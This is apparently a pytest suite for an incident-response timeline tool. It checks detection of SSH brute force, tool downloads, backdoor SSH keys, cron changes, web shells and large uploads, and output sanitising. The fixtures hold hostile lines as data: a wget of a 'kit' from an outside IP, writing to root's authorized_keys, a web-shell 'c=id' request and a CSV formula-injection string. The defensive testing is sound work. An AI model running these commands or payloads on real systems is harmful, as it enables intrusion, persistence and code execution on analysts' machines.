import csv
import io
from datetime import UTC, datetime, timedelta
from pathlib import Path

from irtimeline.analysis import investigate, is_internal
from irtimeline.cli import main
from irtimeline.parsers import Event
from irtimeline.report import to_csv, to_markdown

ROOT = Path(__file__).resolve().parent.parent
EVIL, HOME = "203.0.113.9", "10.0.0.8"


def event(second, kind, ip="", user="", host="web01", **data):
    time = datetime(2026, 1, 1, tzinfo=UTC) + timedelta(seconds=second)
    return Event(time, f"log:{second}", kind, f"{kind} {user}", host, ip, user, data)


def failures(count, start=0, ip=EVIL, gap=1):
    return [event(start + i * gap, "ssh_failure", ip, "bob") for i in range(count)]


def sudo(second, user, command):
    return event(second, "sudo", "", user, command=command)


def request(second, path, ip=EVIL, status=200, agent="Mozilla"):
    return event(second, "web_request", ip, method="GET", path=path, status=status, agent=agent)


def transfer(second, target, sent):
    return event(second, "connection", host="10.0.0.5", target=target, sent=sent)


def titles(events):
    return [finding.title for finding in investigate(events).findings]


BREACH = [*failures(10), event(20, "ssh_login", EVIL, "bob")]


def test_brute_force_then_login():
    incident = investigate(BREACH)
    assert [f.title for f in incident.findings] == ["SSH brute force", "Login after brute force"]
    assert incident.attacker_ips == {EVIL}
    assert list(incident.compromised) == ["bob"]


def test_brute_force_without_login_is_not_a_breach():
    incident = investigate(failures(10))
    assert [f.title for f in incident.findings] == ["SSH brute force"]
    assert not incident.attacker_ips
    assert "No confirmed intrusion" in to_markdown(incident, [])


def test_typos_and_slow_failures_are_ignored():
    assert titles([*failures(3), event(9, "ssh_login", EVIL, "bob")]) == []
    assert titles(failures(20, gap=300)) == []


def test_admin_commands_are_ignored_without_a_link_to_the_attacker():
    commands = [sudo(50, "alice", "/usr/bin/curl https://example.org/a -o /tmp/a")]
    assert "Tool downloaded" not in titles([*BREACH, *commands])


def test_commands_before_the_compromise_are_ignored():
    early = sudo(-5, "bob", "/usr/bin/crontab -e")
    late = sudo(50, "bob", "/usr/bin/crontab -e")
    found = [f for f in investigate([early, *BREACH, late]).findings if "Cron" in f.title]
    assert [f.events[0] for f in found] == [late]


def test_listing_cron_jobs_is_not_a_change():
    assert "Cron job changed" not in titles([*BREACH, sudo(50, "bob", "/usr/bin/crontab -l")])


def test_account_made_by_attacker_is_followed():
    events = [
        *BREACH,
        sudo(50, "bob", "/usr/sbin/useradd helper"),
        event(51, "user_created", user="helper"),
        sudo(90, "helper", "/usr/bin/tee /root/.ssh/authorized_keys"),
    ]
    incident = investigate(events)
    assert incident.created == {"helper"}
    assert "SSH key added" in [f.title for f in incident.findings]


def test_account_made_by_an_admin_is_not_blamed_on_the_attacker():
    events = [
        *BREACH,
        sudo(50, "alice", "/usr/sbin/useradd carol"),
        event(51, "user_created", user="carol"),
    ]
    assert investigate(events).created == set()


def test_login_from_elsewhere_is_left_for_the_analyst():
    incident = investigate([*BREACH, event(900, "ssh_login", HOME, "bob")])
    assert incident.attacker_ips == {EVIL}
    assert len(incident.review) == 1
    assert HOME in incident.review[0]


def test_web_shell_with_encoded_extension():
    assert titles([request(1, "/uploads/a%2ephp?c=id")]) == ["Possible web shell"]
    assert titles([request(1, "/uploads/a.png")]) == []
    assert titles([request(1, "/uploads/a.php", status=404)]) == []


def test_script_used_by_many_visitors_is_part_of_the_site():
    assert titles([request(i, "/media/view.php", ip=f"192.0.2.{i}") for i in range(5)]) == []


def test_web_scan():
    assert titles([request(i, f"/{i}", status=404) for i in range(15)]) == ["Web scan"]
    assert titles([request(i, f"/{i}", status=404) for i in range(5)]) == []
    assert titles([request(1, "/", agent="sqlmap/1.8")]) == ["Web scan"]


def test_upload_is_only_blamed_on_the_attacker_with_a_link():
    big = 200 * 1024 * 1024
    download = sudo(30, "bob", "/usr/bin/wget http://198.51.100.7/kit")
    incident = investigate(
        [*BREACH, download, transfer(60, "198.51.100.7", big), transfer(70, "192.0.2.50", big)]
    )
    found = {f.title: f.severity for f in incident.findings if "upload" in f.title.lower()}
    assert found == {"Large upload": "high", "Large upload to check": "low"}
    assert incident.servers == {"198.51.100.7"}
    assert "192.0.2.50" not in [e.data.get("target") for e in incident.timeline]


def test_internal_transfer_is_ignored():
    assert "upload" not in " ".join(titles([*BREACH, transfer(60, "10.0.0.6", 10**9)])).lower()
    assert is_internal("192.168.1.1")
    assert not is_internal("203.0.113.1")
    assert not is_internal("example.org")


def test_output_neutralises_hostile_text():
    hostile = event(30, "ssh_login", EVIL, "=cmd|' /C calc'!A0")
    hostile.summary = "`x` | [a](http://evil.example)\x1b[31m"
    incident = investigate([*BREACH, hostile])
    report = to_markdown(incident, [])
    assert "`'x' \\| [a](http://evil.example)?[31m`" in report
    rows = list(csv.DictReader(io.StringIO(to_csv(incident.timeline, incident.timeline))))
    assert rows[-1]["user"].startswith("'=")


def test_sample_case_end_to_end(tmp_path):
    samples = ROOT / "samples"
    code = main(
        ["--auth", str(samples / "auth.log"), "--web", str(samples / "access.log")]
        + ["--zeek", str(samples / "conn.log"), "--year", "2026"]
        + ["--timezone", "Europe/Berlin", "--out", str(tmp_path)]
    )
    assert code == 1
    report = (tmp_path / "report.md").read_text(encoding="utf-8")
    expected = [
        "Web scan",
        "Possible web shell",
        "SSH brute force",
        "Login after brute force",
        "Tool downloaded",
        "Account created",
        "SSH key added",
        "Cron job changed",
        "Large upload",
        "History or logs removed",
    ]
    positions = [report.index(f"| {title} |") for title in expected]
    assert positions == sorted(positions), "three logs in three time formats must line up"
    assert "admin ran as root" not in report
    assert "lena" not in report
    # The example in the repository must match what the tool writes today.
    assert report == (ROOT / "example" / "report.md").read_text(encoding="utf-8")


def test_cli_errors(capsys):
    assert main(["--auth", "missing.log"]) == 2
    assert main(["--auth", str(ROOT / "samples" / "auth.log"), "--timezone", "Mars/Base"]) == 2
